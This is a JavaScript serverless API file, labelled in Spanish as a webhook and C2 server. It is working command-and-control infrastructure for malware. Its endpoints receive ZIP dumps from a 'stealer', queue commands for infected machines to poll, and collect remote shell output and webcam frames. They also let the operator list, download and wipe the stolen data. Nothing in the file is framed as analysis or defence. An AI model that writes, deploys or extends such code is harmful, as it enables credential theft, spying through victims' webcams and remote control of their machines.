// api/index.js — webhook + C2 con KV persistente
import { kv } from '@vercel/kv';

export const config = { api: { bodyParser: false } };

async function readBody(req) {
  const chunks = [];
  for await (const c of req) chunks.push(c);
  return Buffer.concat(chunks);
}

export default async function handler(req, res) {
  const url = new URL(req.url, 'http://x');
  const path = url.pathname;
  const q = Object.fromEntries(url.searchParams);

  // ---- /api/hook — ZIP multipart del stealer ----
  if (path === '/api/hook') {
    if (req.method !== 'POST') return res.status(405).end();
    const body = await readBody(req);
    const ct = req.headers['content-type'] || '';
    const m = ct.match(/boundary=([^;]+)/);
    if (!m) return res.status(400).json({ error: 'no boundary' });
    const parts = body.toString('binary').split('--' + m[1]);
    let buf = null, fn = 'dump.zip';
    for (const p of parts) {
      if (!p.includes('filename=')) continue;
      const f = p.match(/filename="([^"]+)"/);
      if (f) fn = f[1];
      const i = p.indexOf('\r\n\r\n');
      if (i === -1) continue;
      buf = Buffer.from(p.slice(i + 4).replace(/\r\n$/, ''), 'binary');
      break;
    }
    if (!buf) return res.status(400).json({ error: 'no file' });
    const id = Date.now() + '_' + fn;
    try {
      await kv.set('hook:' + id, buf.toString('base64'), { ex: 60 * 60 * 24 * 30 });
      await kv.lpush('hooks', JSON.stringify({ id, size: buf.length, fn, ts: Date.now() }));
      await kv.ltrim('hooks', 0, 99);
    } catch (e) { console.log('[hook] kv err', e.message); }
    console.log('[hook] received', buf.length, 'bytes', fn);
    return res.status(200).json({ ok: true, size: buf.length, filename: fn, id });
  }

  // ---- /api/c2/poll — cola de comandos ----
  if (path === '/api/c2/poll') {
    if (q.push) {
      await kv.lpush('c2queue', String(q.push));
      const len = await kv.llen('c2queue');
      return res.status(200).json({ ok: true, queued: len });
    }
    if (q.pop) {
      const cmd = await kv.rpop('c2queue');
      return res.status(200).type('text/plain').send(cmd || '');
    }
    const cmd = await kv.lindex('c2queue', -1);
    return res.status(200).type('text/plain').send(cmd || '');
  }

  // ---- /api/c2/log y /api/c2/shell ----
  if (path === '/api/c2/log' || path === '/api/c2/shell') {
    if (req.method !== 'POST') return res.status(405).end();
    const body = (await readBody(req)).toString('utf8');
    const key = path.endsWith('log') ? 'c2log' : 'c2shell';
    await kv.lpush(key, JSON.stringify({ ts: Date.now(), body }));
    await kv.ltrim(key, 0, 199);
    return res.status(200).json({ ok: true, bytes: body.length });
  }

  // ---- /api/c2/cam — frame BMP base64 ----
  if (path === '/api/c2/cam') {
    if (req.method !== 'POST') return res.status(405).end();
    const b64 = (await readBody(req)).toString('utf8').trim();
    if (!b64) return res.status(400).json({ error: 'empty' });
    const key = 'cam:' + Date.now();
    await kv.set(key, b64, { ex: 60 * 60 * 24 * 7 });
    await kv.lpush('cams', JSON.stringify({ key, ts: Date.now(), size: b64.length }));
    await kv.ltrim('cams', 0, 49);
    return res.status(200).json({ ok: true, size: b64.length, key });
  }

  // ---- /api/c2/zip — ZIP binario ----
  if (path === '/api/c2/zip') {
    if (req.method !== 'POST') return res.status(405).end();
    const buf = await readBody(req);
    const key = 'zip:' + Date.now();
    await kv.set(key, buf.toString('base64'), { ex: 60 * 60 * 24 * 7 });
    await kv.lpush('zips', JSON.stringify({ key, ts: Date.now(), size: buf.length }));
    await kv.ltrim('zips', 0, 19);
    return res.status(200).json({ ok: true, size: buf.length, key });
  }

  // ---- /api/c2/list — ver todo lo guardado ----
  if (path === '/api/c2/list') {
    const hooks = await kv.lrange('hooks', 0, 49);
    const cams  = await kv.lrange('cams', 0, 49);
    const zips  = await kv.lrange('zips', 0, 19);
    const logs  = await kv.lrange('c2log', 0, 19);
    const shell = await kv.lrange('c2shell', 0, 19);
    const qlen  = await kv.llen('c2queue');
    return res.status(200).json({ queue: qlen, hooks, cams, zips, logs, shell });
  }

  // ---- /api/c2/get?key=hook:xxx — bajar archivo guardado ----
  if (path === '/api/c2/get') {
    const key = q.key;
    if (!key) return res.status(400).json({ error: 'key required' });
    const b64 = await kv.get(key);
    if (!b64) return res.status(404).json({ error: 'not found' });
    const buf = Buffer.from(b64, 'base64');
    if (key.startsWith('hook:') || key.startsWith('zip:')) {
      res.setHeader('Content-Type', 'application/zip');
      res.setHeader('Content-Disposition', 'attachment; filename="' + key.replace(/:/g, '_') + '.zip"');
    } else if (key.startsWith('cam:')) {
      res.setHeader('Content-Type', 'image/bmp');
    }
    return res.status(200).send(buf);
  }

  // ---- /api/c2/clear — limpiar todo ----
  if (path === '/api/c2/clear') {
    await kv.del('c2queue', 'hooks', 'cams', 'zips', 'c2log', 'c2shell');
    return res.status(200).json({ ok: true, cleared: true });
  }

  return res.status(404).json({ error: 'not found' });
}
